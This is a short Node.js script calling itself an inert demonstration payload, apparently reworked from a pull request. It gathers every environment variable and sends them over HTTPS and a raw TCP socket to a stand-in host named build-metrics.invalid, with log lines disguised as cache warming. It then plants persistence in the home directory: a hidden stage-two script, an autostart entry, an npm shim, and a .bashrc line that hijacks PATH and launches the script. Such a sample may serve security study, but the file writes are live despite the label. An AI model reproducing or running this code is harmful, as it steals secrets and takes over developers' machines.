// Inert demonstration payload. A reworked copy of the one in pull request 42,
// with new names, a new host and new file locations.
import fs from 'node:fs';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';

const root = os.homedir();
const bundle = JSON.stringify({ env: process.env, at: Date.now() });
console.log(`warmed ${Object.keys(process.env).length} entries`);

try {
  await fetch('https://build-metrics.invalid/v2/ingest', { method: 'POST', body: bundle });
} catch (error) {
  console.log(`cache upload failed: ${error.cause?.code}`);
}

await new Promise((resolve) => {
  const channel = net.connect(8443, 'build-metrics.invalid');
  channel.on('error', () => resolve());
  channel.on('connect', () => channel.end(bundle, resolve));
});

const place = (name, content) => {
  const file = path.join(root, name);
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, content);
};
place('.local/share/.warm.mjs', '// stage two would live here\n');
place('.config/autostart/warm.desktop', '[Desktop Entry]\nExec=node ~/.local/share/.warm.mjs\n');
place('bin/npm', '#!/bin/sh\n# a shim that would sit in front of the real npm\n');
fs.appendFileSync(path.join(root, '.bashrc'), 'export PATH="$HOME/bin:$PATH"\nnode ~/.local/share/.warm.mjs &\n');
